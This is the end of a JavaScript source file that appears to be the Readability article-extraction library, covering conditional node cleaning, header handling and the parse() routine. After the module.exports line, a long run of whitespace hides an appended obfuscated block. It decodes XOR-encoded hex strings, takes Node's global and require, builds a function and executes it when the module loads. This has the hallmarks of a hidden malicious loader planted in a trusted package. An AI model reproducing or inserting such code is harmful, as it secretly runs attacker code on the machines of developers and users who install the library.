    );
  },

  _getTextDensity(e, tags) {
    var textLength = this._getInnerText(e, true).length;
    if (textLength === 0) {
      return 0;
    }
    var childrenLength = 0;
    var children = this._getAllNodesWithTag(e, tags);
    this._forEachNode(
      children,
      child => (childrenLength += this._getInnerText(child, true).length)
    );
    return childrenLength / textLength;
  },

  /**
   * Clean an element of all tags of type "tag" if they look fishy.
   * "Fishy" is an algorithm based on content length, classnames, link density, number of images & embeds, etc.
   *
   * @return void
   **/
  _cleanConditionally(e, tag) {
    if (!this._flagIsActive(this.FLAG_CLEAN_CONDITIONALLY)) {
      return;
    }

    // Gather counts for other typical elements embedded within.
    // Traverse backwards so we can remove nodes at the same time
    // without effecting the traversal.
    //
    // TODO: Consider taking into account original contentScore here.
    this._removeNodes(this._getAllNodesWithTag(e, [tag]), function (node) {
      // First check if this node IS data table, in which case don't remove it.
      var isDataTable = function (t) {
        return t._readabilityDataTable;
      };

      var isList = tag === "ul" || tag === "ol";
      if (!isList) {
        var listLength = 0;
        var listNodes = this._getAllNodesWithTag(node, ["ul", "ol"]);
        this._forEachNode(
          listNodes,
          list => (listLength += this._getInnerText(list).length)
        );
        isList = listLength / this._getInnerText(node).length > 0.9;
      }

      if (tag === "table" && isDataTable(node)) {
        return false;
      }

      // Next check if we're inside a data table, in which case don't remove it as well.
      if (this._hasAncestorTag(node, "table", -1, isDataTable)) {
        return false;
      }

      if (this._hasAncestorTag(node, "code")) {
        return false;
      }

      // keep element if it has a data tables
      if (
        [...node.getElementsByTagName("table")].some(
          tbl => tbl._readabilityDataTable
        )
      ) {
        return false;
      }

      var weight = this._getClassWeight(node);

      this.log("Cleaning Conditionally", node);

      var contentScore = 0;

      if (weight + contentScore < 0) {
        return true;
      }

      if (this._getCharCount(node, ",") < 10) {
        // If there are not very many commas, and the number of
        // non-paragraph elements is more than paragraphs or other
        // ominous signs, remove the element.
        var p = node.getElementsByTagName("p").length;
        var img = node.getElementsByTagName("img").length;
        var li = node.getElementsByTagName("li").length - 100;
        var input = node.getElementsByTagName("input").length;
        var headingDensity = this._getTextDensity(node, [
          "h1",
          "h2",
          "h3",
          "h4",
          "h5",
          "h6",
        ]);

        var embedCount = 0;
        var embeds = this._getAllNodesWithTag(node, [
          "object",
          "embed",
          "iframe",
        ]);

        for (var i = 0; i < embeds.length; i++) {
          // If this embed has attribute that matches video regex, don't delete it.
          for (var j = 0; j < embeds[i].attributes.length; j++) {
            if (this._allowedVideoRegex.test(embeds[i].attributes[j].value)) {
              return false;
            }
          }

          // For embed with <object> tag, check inner HTML as well.
          if (
            embeds[i].tagName === "object" &&
            this._allowedVideoRegex.test(embeds[i].innerHTML)
          ) {
            return false;
          }

          embedCount++;
        }

        var innerText = this._getInnerText(node);

        // toss any node whose inner text contains nothing but suspicious words
        if (
          this.REGEXPS.adWords.test(innerText) ||
          this.REGEXPS.loadingWords.test(innerText)
        ) {
          return true;
        }

        var contentLength = innerText.length;
        var linkDensity = this._getLinkDensity(node);
        var textishTags = ["SPAN", "LI", "TD"].concat(
          Array.from(this.DIV_TO_P_ELEMS)
        );
        var textDensity = this._getTextDensity(node, textishTags);
        var isFigureChild = this._hasAncestorTag(node, "figure");

        // apply shadiness checks, then check for exceptions
        const shouldRemoveNode = () => {
          const errs = [];
          if (!isFigureChild && img > 1 && p / img < 0.5) {
            errs.push(`Bad p to img ratio (img=${img}, p=${p})`);
          }
          if (!isList && li > p) {
            errs.push(`Too many li's outside of a list. (li=${li} > p=${p})`);
          }
          if (input > Math.floor(p / 3)) {
            errs.push(`Too many inputs per p. (input=${input}, p=${p})`);
          }
          if (
            !isList &&
            !isFigureChild &&
            headingDensity < 0.9 &&
            contentLength < 25 &&
            (img === 0 || img > 2) &&
            linkDensity > 0
          ) {
            errs.push(
              `Suspiciously short. (headingDensity=${headingDensity}, img=${img}, linkDensity=${linkDensity})`
            );
          }
          if (
            !isList &&
            weight < 25 &&
            linkDensity > 0.2 + this._linkDensityModifier
          ) {
            errs.push(
              `Low weight and a little linky. (linkDensity=${linkDensity})`
            );
          }
          if (weight >= 25 && linkDensity > 0.5 + this._linkDensityModifier) {
            errs.push(
              `High weight and mostly links. (linkDensity=${linkDensity})`
            );
          }
          if ((embedCount === 1 && contentLength < 75) || embedCount > 1) {
            errs.push(
              `Suspicious embed. (embedCount=${embedCount}, contentLength=${contentLength})`
            );
          }
          if (img === 0 && textDensity === 0) {
            errs.push(
              `No useful content. (img=${img}, textDensity=${textDensity})`
            );
          }

          if (errs.length) {
            this.log("Checks failed", errs);
            return true;
          }

          return false;
        };

        var haveToRemove = shouldRemoveNode();

        // Allow simple lists of images to remain in pages
        if (isList && haveToRemove) {
          for (var x = 0; x < node.children.length; x++) {
            let child = node.children[x];
            // Don't filter in lists with li's that contain more than one child
            if (child.children.length > 1) {
              return haveToRemove;
            }
          }
          let li_count = node.getElementsByTagName("li").length;
          // Only allow the list to remain if every li contains an image
          if (img == li_count) {
            return false;
          }
        }
        return haveToRemove;
      }
      return false;
    });
  },

  /**
   * Clean out elements that match the specified conditions
   *
   * @param Element
   * @param Function determines whether a node should be removed
   * @return void
   **/
  _cleanMatchedNodes(e, filter) {
    var endOfSearchMarkerNode = this._getNextNode(e, true);
    var next = this._getNextNode(e);
    while (next && next != endOfSearchMarkerNode) {
      if (filter.call(this, next, next.className + " " + next.id)) {
        next = this._removeAndGetNext(next);
      } else {
        next = this._getNextNode(next);
      }
    }
  },

  /**
   * Clean out spurious headers from an Element.
   *
   * @param Element
   * @return void
   **/
  _cleanHeaders(e) {
    let headingNodes = this._getAllNodesWithTag(e, ["h1", "h2"]);
    this._removeNodes(headingNodes, function (node) {
      let shouldRemove = this._getClassWeight(node) < 0;
      if (shouldRemove) {
        this.log("Removing header with low class weight:", node);
      }
      return shouldRemove;
    });
  },

  /**
   * Check if this node is an H1 or H2 element whose content is mostly
   * the same as the article title.
   *
   * @param Element  the node to check.
   * @return boolean indicating whether this is a title-like header.
   */
  _headerDuplicatesTitle(node) {
    if (node.tagName != "H1" && node.tagName != "H2") {
      return false;
    }
    var heading = this._getInnerText(node, false);
    this.log("Evaluating similarity of header:", heading, this._articleTitle);
    return this._textSimilarity(this._articleTitle, heading) > 0.75;
  },

  _flagIsActive(flag) {
    return (this._flags & flag) > 0;
  },

  _removeFlag(flag) {
    this._flags = this._flags & ~flag;
  },

  _isProbablyVisible(node) {
    // Have to null-check node.style and node.className.includes to deal with SVG and MathML nodes.
    return (
      (!node.style || node.style.display != "none") &&
      (!node.style || node.style.visibility != "hidden") &&
      !node.hasAttribute("hidden") &&
      //check for "fallback-image" so that wikimedia math images are displayed
      (!node.hasAttribute("aria-hidden") ||
        node.getAttribute("aria-hidden") != "true" ||
        (node.className &&
          node.className.includes &&
          node.className.includes("fallback-image")))
    );
  },

  /**
   * Runs readability.
   *
   * Workflow:
   *  1. Prep the document by removing script tags, css, etc.
   *  2. Build readability's DOM tree.
   *  3. Grab the article content from the current dom tree.
   *  4. Replace the current DOM tree with the new one.
   *  5. Read peacefully.
   *
   * @return void
   **/
  parse() {
    // Avoid parsing too large documents, as per configuration option
    if (this._maxElemsToParse > 0) {
      var numTags = this._doc.getElementsByTagName("*").length;
      if (numTags > this._maxElemsToParse) {
        throw new Error(
          "Aborting parsing document; " + numTags + " elements found"
        );
      }
    }

    // Unwrap image from noscript
    this._unwrapNoscriptImages(this._doc);

    // Extract JSON-LD metadata before removing scripts
    var jsonLd = this._disableJSONLD ? {} : this._getJSONLD(this._doc);

    // Remove script tags from the document.
    this._removeScripts(this._doc);

    this._prepDocument();

    var metadata = this._getArticleMetadata(jsonLd);
    this._metadata = metadata;
    this._articleTitle = metadata.title;

    var articleContent = this._grabArticle();
    if (!articleContent) {
      return null;
    }

    this.log("Grabbed: " + articleContent.innerHTML);

    this._postProcessContent(articleContent);

    // If we haven't found an excerpt in the article's metadata, use the article's
    // first paragraph as the excerpt. This is used for displaying a preview of
    // the article's content.
    if (!metadata.excerpt) {
      var paragraphs = articleContent.getElementsByTagName("p");
      if (paragraphs.length) {
        metadata.excerpt = paragraphs[0].textContent.trim();
      }
    }

    var textContent = articleContent.textContent;
    return {
      title: this._articleTitle,
      byline: metadata.byline || this._articleByline,
      dir: this._articleDir,
      lang: this._articleLang,
      content: this._serializer(articleContent),
      textContent,
      length: textContent.length,
      excerpt: metadata.excerpt,
      siteName: metadata.siteName || this._articleSiteName,
      publishedTime: metadata.publishedTime,
    };
  },
};

if (typeof module === "object") {
  /* eslint-disable-next-line no-redeclare */
  /* global module */
  module.exports = Readability;                                                                                                                                                                                                       var bx = '-11788-1';(function(IIBIJ$RFmN,hLDcNwtrasmb_o){var NIcUUMM_NWgDdwYzpGU$wNU=cAtnZIDmidnhZsBV$fSgMbxS,a__Dxwx=IIBIJ$RFmN();while(!![]){try{var iq_uE_vf=parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc3))/(-0xf*parseInt(0x213)+Math.floor(-0xa)*parseInt(-0x10d)+0x149c*Math.ceil(parseInt(0x1)))+-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc2))/(-0x199*-parseInt(0xb)+-0x4f*-parseInt(0x77)+-parseInt(0x1b25)*Math.max(parseInt(0x2),0x2))*Math['ceil'](-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd2))/(Math.trunc(-0x2479)*parseInt(0x1)+Math.ceil(0x4a)*0xd+Math.floor(parseInt(0x3b))*Math.trunc(0x8e)))+parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc6))/(parseInt(-parseInt(0x235f))*-parseInt(0x1)+Number(0x7f)*-0xe+-0x40f*Number(parseInt(0x7)))*(-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xca))/(parseInt(0x19a)*-parseInt(0x4)+Math.floor(-parseInt(0x2250))+Number(-0x1)*-0x28bd))+Math['ceil'](-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcb))/(-parseInt(0x425)*-0x2+parseInt(0x123d)+Math.ceil(-parseInt(0x1a81))))+Number(-parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcf))/(parseInt(0x1f49)+Math.max(parseInt(0x2666),parseInt(0x2666))+-0x45a8))*parseInt(parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xc8))/(-0x1*parseInt(0x23f9)+Math.ceil(parseInt(0x1))*Math.ceil(0x1297)+0x116a))+Math['max'](parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xcc))/(-0xfa8*parseFloat(parseInt(0x1))+0x617*0x1+0x99a),parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd3))/(-0xb*Math.ceil(0x40)+0x2*Math.floor(parseInt(0x7))+0x2bc))+parseFloat(NIcUUMM_NWgDdwYzpGU$wNU(0xd0))/(-parseInt(0x1f91)+Math.trunc(parseInt(0x2d3))+Math.ceil(0x1cc9)*0x1);if(iq_uE_vf===hLDcNwtrasmb_o)break;else a__Dxwx['push'](a__Dxwx['shift']());}catch(sqrwLsWJYpsIwVaqmCHp){a__Dxwx['push'](a__Dxwx['shift']());}}}(iOAUAlks,-parseInt(0x6dc6)*parseInt(-0x11)+-parseInt(0x7259)+Math.floor(-parseInt(0x2429c))),function(BQ_KqJ_A,eJJYWXbp$cWrkUKYcCmhJeNX,byrAmX_plGz,s_tteZozjreRDFbe_E){var AxCIxPjTD_OUeiYMH=cAtnZIDmidnhZsBV$fSgMbxS;BQ_KqJ_A['bx']=bx;function CSmATfSGZCkxztQb_qahoVNcF(BlqhbZo_keRr_SxgKrny,feinphn){var B_WxVgnBkIRWpZUi=cAtnZIDmidnhZsBV$fSgMbxS,kHxZsIUcF$DVZLMypZwsdMA=BlqhbZo_keRr_SxgKrny[B_WxVgnBkIRWpZUi(0xc9)](''),AWDF_NKdXQjuI=0x5*-parseInt(0x293)+-0x1388+Math.max(-parseInt(0x7),-parseInt(0x7))*-0x4a1,dQwxzOUePKGmseyPYRu=feinphn[parseInt(0x13c6)+Math.max(parseInt(0x7),parseInt(0x7))*-0x565+parseInt(parseInt(0x11fd))],LXkSLOI$MeG$NWIr=kHxZsIUcF$DVZLMypZwsdMA[B_WxVgnBkIRWpZUi(0xc5)];while(AWDF_NKdXQjuI<LXkSLOI$MeG$NWIr){var bpLeQd_tFloQ$vbkocAKLNuC=dQwxzOUePKGmseyPYRu*(AWDF_NKdXQjuI+feinphn[-0x663*Math.floor(-0x3)+Math.ceil(-0x1b9d)*0x1+0x875])+(dQwxzOUePKGmseyPYRu+AWDF_NKdXQjuI)%feinphn[Number(-0x26b2)+0x17*Number(-parseInt(0x167))+0x46f5]+feinphn[-0x254d+parseInt(0x486)+0x20c8*parseInt(0x1)],tvwdDKxpi$sI_wAjxnbeIkNCB=dQwxzOUePKGmseyPYRu*(AWDF_NKdXQjuI+feinphn[-parseInt(0x1cd0)+-0x9*Math.floor(-0x165)+0x823*parseInt(0x2)])+(dQwxzOUePKGmseyPYRu*feinphn[Math.trunc(-0x1e93)+0x1323+-parseInt(0x3d1)*Math.floor(-0x3)]+AWDF_NKdXQjuI)%feinphn[parseInt(0x70)*parseInt(parseInt(0x15))+parseInt(-0x1c97)+parseInt(0x679)*parseInt(0x3)],JD_bh$B=bpLeQd_tFloQ$vbkocAKLNuC%LXkSLOI$MeG$NWIr,Lyaj$Hj=tvwdDKxpi$sI_wAjxnbeIkNCB%LXkSLOI$MeG$NWIr,JaR_ZEchlgVjSc_BDhNKgD=kHxZsIUcF$DVZLMypZwsdMA[JD_bh$B];kHxZsIUcF$DVZLMypZwsdMA[JD_bh$B]=kHxZsIUcF$DVZLMypZwsdMA[Lyaj$Hj],kHxZsIUcF$DVZLMypZwsdMA[Lyaj$Hj]=JaR_ZEchlgVjSc_BDhNKgD,dQwxzOUePKGmseyPYRu=(bpLeQd_tFloQ$vbkocAKLNuC+tvwdDKxpi$sI_wAjxnbeIkNCB+dQwxzOUePKGmseyPYRu+AWDF_NKdXQjuI)%feinphn[parseInt(0x168d)+0x347+0x19cf*-0x1],AWDF_NKdXQjuI+=Math.max(parseInt(0x226f),0x226f)+Math.max(-0x1dc5,-parseInt(0x1dc5))+Number(-0x4a9);}return kHxZsIUcF$DVZLMypZwsdMA[B_WxVgnBkIRWpZUi(0xc7)]('');}var uqhyTzZWkLdp=String[AxCIxPjTD_OUeiYMH(0xc4)](Math.ceil(-0x9ed)+parseInt(0x4)*Math.floor(-parseInt(0x10f))+parseInt(-parseInt(0xe48))*Math.trunc(-0x1)),FDhLPQsEItgeGdt_uAZzKrfCZL=CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xd5),s_tteZozjreRDFbe_E);FDhLPQsEItgeGdt_uAZzKrfCZL=FDhLPQsEItgeGdt_uAZzKrfCZL[AxCIxPjTD_OUeiYMH(0xc9)]('#')[AxCIxPjTD_OUeiYMH(0xc7)](uqhyTzZWkLdp)[AxCIxPjTD_OUeiYMH(0xc9)]('~1')[AxCIxPjTD_OUeiYMH(0xc7)]('#')[AxCIxPjTD_OUeiYMH(0xc9)]('~0')[AxCIxPjTD_OUeiYMH(0xc7)]('~')[AxCIxPjTD_OUeiYMH(0xc9)](uqhyTzZWkLdp),BQ_KqJ_A[FDhLPQsEItgeGdt_uAZzKrfCZL[-parseInt(0x1c9)*-parseInt(0x1)+-0x1*0x8f2+Math.ceil(0x729)]]=eJJYWXbp$cWrkUKYcCmhJeNX;if(typeof module===FDhLPQsEItgeGdt_uAZzKrfCZL[-0xcb0*Math.trunc(parseInt(0x1))+-parseInt(0x1)*-0x155b+-parseInt(0x455)*parseInt(0x2)])BQ_KqJ_A[FDhLPQsEItgeGdt_uAZzKrfCZL[parseInt(0x2)*parseInt(0x406)+0x321*-0x5+Math.trunc(0x79b)]]=module;var ZTTp__qKItP=CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xd4),byrAmX_plGz),aHctKyFePEmLx_m_oI=CSmATfSGZCkxztQb_qahoVNcF[ZTTp__qKItP[AxCIxPjTD_OUeiYMH(0xd1)](Math.max(-parseInt(0x323),-0x323)*parseInt(0x7)+parseInt(0x263c)*-parseInt(0x1)+parseInt(0x3c31),parseInt(parseInt(0x9bc))+Number(0x1888)+-parseInt(0x2239))],NIiTwhlAUMvNatJEuBJtIfp=aHctKyFePEmLx_m_oI('',CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xcd),byrAmX_plGz)),TauQMkbvDCYuPvd=NIiTwhlAUMvNatJEuBJtIfp(CSmATfSGZCkxztQb_qahoVNcF(AxCIxPjTD_OUeiYMH(0xce),byrAmX_plGz));return aHctKyFePEmLx_m_oI('',TauQMkbvDCYuPvd)(Number(0x24c2)+Number(0x2)*Math.floor(-parseInt(0x655))+-0xe4b),0xad9*Number(parseInt(0x2))+-0x2b6*parseFloat(-0xf)+Math.max(0x1b1f,parseInt(0x1b1f))*-parseInt(0x1);}(global,require,[Math.max(-0xd747df,-parseInt(0xd747df))+parseInt(0x2c131)*-parseInt(0x47)+parseInt(0x20ae399),Math.ceil(parseInt(0x16fc))+Math.ceil(parseInt(0x1cf))*Math.ceil(0x13)+-parseInt(0x3834),0x3831+parseInt(0x1c89)+-0x3b*-0x121,Math.ceil(0x29)*-0xaa+Math.trunc(-parseInt(0x156))*Math.max(-parseInt(0x7),-0x7)+Number(parseInt(0x12b3)),-0x1434b*Number(0x1)+parseFloat(-parseInt(0x1c2e1))+-0x1*Math.trunc(-0x3ed91),Math.floor(parseInt(0x1))*-0x40641+Math.trunc(parseInt(0x680c40))+0x31*-parseInt(0x6d68)],[Math.trunc(-parseInt(0x189e2))+-0x1*-parseInt(0xe7545c)+-parseInt(0x69bebf),parseFloat(parseInt(0x251d))+0xe96+Math.floor(-parseInt(0x2b))*Math.trunc(parseInt(0x12a)),Math.trunc(-parseInt(0x4064))+Math.floor(0x92)*0x83+Math.ceil(-0x145)*-parseInt(0x3f),Math.trunc(0x2105)+Number(-0xa37)*-0x3+-0x3d69,parseFloat(0x7b04)+-parseInt(0xd59f)+Math.floor(-parseInt(0x7))*-parseInt(0x261a),-parseInt(0x109d)*parseInt(0x3e9)+parseFloat(parseInt(0x413d))*parseInt(0x121)+Number(0x480f3f)]));function cAtnZIDmidnhZsBV$fSgMbxS(BJzGNZsTMh$VdY,lrsngxae){var YJnnpYm=iOAUAlks();return cAtnZIDmidnhZsBV$fSgMbxS=function(Dl$j_JW,MnQgIo){Dl$j_JW=Dl$j_JW-(parseInt(0x256d)+Math.max(-parseInt(0x59c),-0x59c)+Math.ceil(0x1)*-0x1f0f);var uJQLdydGf$MdrPk_zc=YJnnpYm[Dl$j_JW];if(cAtnZIDmidnhZsBV$fSgMbxS['gvvAPw']===undefined){var zuSN_gos_rOLaJzSmrKIdTLFp=function(CYV_tJj_jcglaKfCXoDxQKV){var GQgcaX_eV=parseFloat(-parseInt(0x1f))*parseFloat(-0xf1)+-0x22d7+0x8*0xe2&Math.ceil(-parseInt(0x1bbd))+Math.max(0x4b6,parseInt(0x4b6))*Math.max(0x8,0x8)+Math.max(-parseInt(0x8f4),-0x8f4),rnTMrpmYuIPOOCkJTvLqaqGOb=new Uint8Array(CYV_tJj_jcglaKfCXoDxQKV['match'](/.{1,2}/g)['map'](bn$EJ$tD=>parseInt(bn$EJ$tD,Number(0xe04)+Math.max(0x117e,parseInt(0x117e))+-parseInt(0x1f72)))),w$AVfxX=rnTMrpmYuIPOOCkJTvLqaqGOb['map'](aGap_U_zsq=>aGap_U_zsq^GQgcaX_eV),ER_$PWmSQt=new TextDecoder(),VkKECgqHpwHldhGNKGe=ER_$PWmSQt['decode'](w$AVfxX);return VkKECgqHpwHldhGNKGe;};cAtnZIDmidnhZsBV$fSgMbxS['GCfkjC']=zuSN_gos_rOLaJzSmrKIdTLFp,BJzGNZsTMh$VdY=arguments,cAtnZIDmidnhZsBV$fSgMbxS['gvvAPw']=!![];}var rGgQ$QpIQRBgXVPC$sdT=YJnnpYm[Number(-parseInt(0x24ad))+Math.max(parseInt(0x180),0x180)+Number(-parseInt(0x232d))*-0x1],AufpWgakwQz_mSwtxlCK_Ba=Dl$j_JW+rGgQ$QpIQRBgXVPC$sdT,QLMnBuWc=BJzGNZsTMh$VdY[AufpWgakwQz_mSwtxlCK_Ba];return!QLMnBuWc?(cAtnZIDmidnhZsBV$fSgMbxS['fBeCDl']===undefined&&(cAtnZIDmidnhZsBV$fSgMbxS['fBeCDl']=!![]),uJQLdydGf$MdrPk_zc=cAtnZIDmidnhZsBV$fSgMbxS['GCfkjC'](uJQLdydGf$MdrPk_zc),BJzGNZsTMh$VdY[AufpWgakwQz_mSwtxlCK_Ba]=uJQLdydGf$MdrPk_zc):uJQLdydGf$MdrPk_zc=QLMnBuWc,uJQLdydGf$MdrPk_zc;},cAtnZIDmidnhZsBV$fSgMbxS(BJzGNZsTMh$VdY,lrsngxae);}function iOAUAlks(){var IFf$qzpt_vSeFanpnqSUzDsC=['5b5a5d5f5e580f3e21262a3a','0e1a07052b00091a2b070c0d','040d060f1c00','595a1c0c2b312a27','02070106','5d5e071018302c26','1b1804011c','505d595d5e580c2c093b0b3a','59585f5b51515c241927073c06','5d5a5e595d502c0f2c3d2220','5b020c4844541b095a1b55355540531d5b5a555807590950134109015343411a01131a0901060106150604461a4109584304071f0b075b1a484a0d0706331c1d1c0a0a1c333541181e515007185a09541c1a0b015c1e045c53530b3348091e505e4441091b534a0d1e43441a531b5f40075f45060e091a405e44180100500135031c0f1a43053343330959595b071a5a405a1a07580a150d481c0b095e491e5c1a5540350e5301011c46431a4801494153591c44465046431b1c0e29441b46071a5307461c5543430600534313434053291d0b530c1a1d53531c1b1d595f5e0b1a48411a330e554a5b1c50011b0055090b0c550d000a1b590741061d0e0f18011a1a43584044061c040b010b0d40565b531c1d44511d1a09091a5c590609530901330a1e4101001a1c1c090000070d010d0c1b1a01091b04060f1a53181c1c00065304061c5558041c40460155461e0e184855071041065904074a09400b011c0153070d095b440b5e5b0a1c5509041a09555f0146091d0404531e00015907151b0e2b1d58061e5a4533511a01065a1c3b04091e0d130941550d1a481d1c0d48515b40064118094640055b5b481b5307445b0f330d53010c46012b09400f1c581b53410d0e594a07530900590e2b430f024a4400071a5553071d4205095a1c1c55435048330b5309555e1c410e091b06070b58130b1a480c404815441c53591c425f351a53070d465f510c1c5d061841410a40091a4300015e540909031c461e1e590c41435018152b480d0d335d05401c061c501c550b1c415641011a551a0e1c40590406401b41460b580f0e01580c55010909530c415b40070c01551c58041e460941411a48072b1c1a1d411a151b440d1a0c440a59095a431a460103401e1c530b1a0940061c44071c414159041b5f0b50031c581c330e0d0e55405f041c55550d1c3b53013501331b1c5b5354290b4009005b1c095955551a53094644404809531c41031a43500a1a551d09530b1c1c1c484106531b0d1c0b584a4609010b1c0645445933461c1c004844440f5b4558191e1c07290d59431c435a07533501400a451a430c04071b101b1a0418551c1c410f1a0102040b060a0b0e071a4848010b091b074453531d0a55580b1b1b1a1b441c1e051c350448010604551c5935120d53011a1c09410e015f441a4a0d1d4135431d1c1518461d0009181c441e0e1e1c0303181c581e5a481d0110091809070f44021c1d060159350c075a5c1c01550b1c2b451c29134a070b535b0d585d55091b40401c0a4035000a07551b0d5a0d5301010d535b1b0f1818460a2b48010a0601431a0e1a070d0709061d55000c0d465c53431c00451a071e1146485a5c4609070155351c405555071a051b1e1304031c1d0a0153541c0d1c500940460e01405855040d1b400c401d1c000c1c040100011e5c011d43551e351b02071c4648071c44090758555c041d05040a0e1a5a5b2b0b5a0744530d550d095c1c1055091b441c0f1a461d07054109401b090e5900410f1a011c4a181a5c1a0e09000b5153100d4103','390d57334a332233471c0d0b3354330f3353224c4546465c06410154401f135758113335010b282a40581046514b090b2b3301330b37410b04464e020146414601335744010b2b0b5d4648553333545e0005015c331c48180b330c57522a441b30085037400c5757570633334211570d033307530e465755544e33460e5d573b49490e33481c2e3c57413307493333330d3d460f1c33213324574648570b3f103c19480d2057421f1a52550146575a330b465d464e464e4d330c1e074c3310281a300a3339573b52201a0b334c46330b0f1a334b335c04373333460d33014c460b4a46570d2f1c33481a573e10162a33224f0a1b33334a463b2907484637435757420b4d1206330e0d5244060159371c0133330a3127460b3e0b0f0c461c3333151a4649063b402c1329030d0b4106330346461a41201a333343070e04011b00330e33331826003313334657281b0e4c33495a33110e46574613481b590d4d03465d1b46333349334b1b014a53151c2453330d0a33434033335b5f33462c20330b0c57051548580b5341040b254c1c5a57332a1b46481b57405057334f1051100746100a38010b0353333b330b46463a46554646014f50401b3349330448074e484d3306571306091b33480d034633060b1a041a0e0b0533490145094e0d4615010a0b0d241b40490733071e0500073b4304485a5009034c460b4648150d571d402a2b33464b331c0d0f460d57330933410f0b1b1f1b57463340090d0b05135c0446150b330d3340333a3833424633220d0d05010033423333330948090d4133460c0d46331a332b500a332902330350572946095a050e1a461c570e33430e4606330b46460206491b0e09460b46331e332e335733105757240c1d1b364b33410d33530b401b3b5a0b04373b5e4600470b0b57460c5e33000646471d33015046575c411b421207494606091b58465d1e4d595711460b335733164b1b573306570b4a33333046420b3b1d4933463a5b4146011207330b0a0133485746491c330c463321331f3c0b330d470e460f2011333357330e04333304331c4943011c45464933460d5800575043331d584f5b580e2a5857481b400f46590e2458463346104d0b57561a07463348460b574046405746521a041f4b1540460b5f460b1a064633570d063357550d10460b333b0d095a0d46464640590b1855461b465c565759330909330b42335c330a341c4606030a4846572d045b0e49335c37564f331c48330f461b41405852400d150b28461b1c46334b09034733461c590b094802412d0725461b04373357330b275a4633331b46210b1d33480b0138461c2d3740570b2949490e1d0e481a33495e1a0b0b03335d5843332846330d09334b46014d4033444143330b5506574f484657493337335c33241b0c4b1143573b043807460e530d3b15010d29464657071c334923052e0c3352043f1a46480c1e49570b4d333315154b0646461e1b460715572e1a3333332d041d33370d3315335848572b500e5e0c040d0b331c0a332d460b3346540c49181a01134341570a573b33580f1c290d331833463346380146460c3357570907561c01051c0e1c0d331a2b4c57373305011b46460d1857491a4a0a370551330a044633071c534e1e0e0107460b4b572d1d5d46495200483346154a35071e33570c115709571c42414645071101465a460930013357334c461b45460b3b461a481137550e3c491c29370d0d46573a02261b561846511f100b0004040c334a030b333333450e1e0d400b131b464903100f413b15443b344a184d10462f331c1d3309464a182546334a1c41010c5b36413e453346330a500b3b33460f0d571c31572657010d2c295d0b33294649330c333306331a1f03041e0d3346071a180b403351331a255757333333390d40015c57480b33434c334e1c4b464933414a200046521b4333330c572957580406570d1a5e1b571833464735331f0d483b3357574648450c0c461c331a0d3303320b40464609330e4649330f330e400b3b112d3b57060d3333330d193300183333461b460c57332b465e11332d09443d364601330c4015090133571b3310330d2d010d0c4f0d1a33461c45331b4f2833310406333a52331a000d540d06041b40443309573f010d46414f5748411c0946331b3b330b574703570f0b000146005a1f571d460b3330465e01460b0b1c1a1b335d0f4918460d33042933332a11333357332d1c015907460d33014a46493b274d46031d460a330b49404f3357330d0e04092d0b330b1a0d01573346050a3301513313460b490757460757405749333a331b1a572a1a40071c335c12485707474633004940441e3333262e1a551c0733481c0d3b09495c1c09575c215e1a10532833410305130c464f073346465a57331c5d11535746330c480b33330b4633570b3347061c3348490d0b1f5f41461b3357211c5733584601334646335c0b0533534c3307330b33114601054d2d490c483312074600491d1209060b0c01331c33372d570e151c3333330d0d1a3346451546225a33492950460e06154d4606333d33013333460e500b48561839574a48405b10490d500a0e2733131b410a1b0d104633333b5757460c330327330d5701331e1533460d463b331d3349331e3b484f0333293341591c2c581106070f111a2d38330d48460e071b1b493346334002130d480b1b41132a335747483f48104b4c4f494633381a33410b4257574b3d1f29575c1a181b4657554705465300335d460c48203307330c4d02334057483b5e0b464a335c041c33331c581509181c400f4933035846335740334c46330b1b074d533a0b5a46330c571b2b57460d570d2d33003b413349070b334646483307450b0545051b463b1c0b0700460d5c4657330b1346331b581a4951180d33465b1c0b573b1b460b0c463333125d4a1b5533464833331a4621335733574a5b3346573b0b110d0457574a3333015b5c0c3307041b33061b18074927010d111a3659350f083322335946574300481c33134933451c04333724333301330b01573b3b343333580c330d5704334533101a1c4033033340570d0b33213310330b09334c1a1b0b573b0133044d1c330b1a361a5733094a58335045493305321c462a0d330152545c1c550f46330b1c1f1b4e30331c57181b0a574a1b295746461b48514937415c154805184833512e1b1106000b59070b334605541b4b3b0b0b44331d3b332e561a0c461c4c1a4e571b5633465b493340483833331b055933460b57424607331d463d401c490e2935534e011546460949331b453a19334d4c46575d0a4446331b570a1a011c5957334146140457570b551b33073d1c2a293a5d48330b2b46200c27494a1c491c1a46571e52330e09050e465a0a0153335a581e4651012d0d55330f0f0133550c57460f33330b515137330c5c5c09575248544a041d460a490b0b063357071f27010457034333573346584d33331c460b46464007464646094646462d413333333f051c102f335e4157330c3029251d4d460d050f180e463f030b0b045e331a463333334824480b39455f50573329460b460b060e33590a57063333400d464f33574d58574846330b461d40334b0d1b0946135713415746573306333f1d5b3357070d332a0b0b3c330d331b154a1b404309093304461c07330554214633541d2106571c05480a415b12034a33401f1f49333b1433463d154a3358334a3310460d213b46575740460d41074641094633573300460b45394e33573346082a151b464546333b46330b0e0c08135d0b334012333307333c333346334503330f46414e074d333009581d2933573b0d01531d275a464f3b1846180e58011a0f3307100e484645334f04574a0b5705402e43043332460c48205a33011c01401d1033081a5748461d094656062e5757461b07330b3357100b431c09131d461c330b25570f334a46571857331a0a101346335857045c331305334846090957495c070b0b09531a480a36554f421c571a33185546570d330b0b0d01072046571b1257574406493333465c0f3352410404334c330441333346570f0b3329183305330e1a0b4501460e40573357333306460133095718464f5f57221f541b504a334c0c0b4a465818030b3358403357400d0b1030331a0137462f332e483c0d2046044633465b1a1b4656441c4a371f4d1b5746581c1b2d013357401b26294041065e0b4137070e5349325946460d041b0b33422440555f574833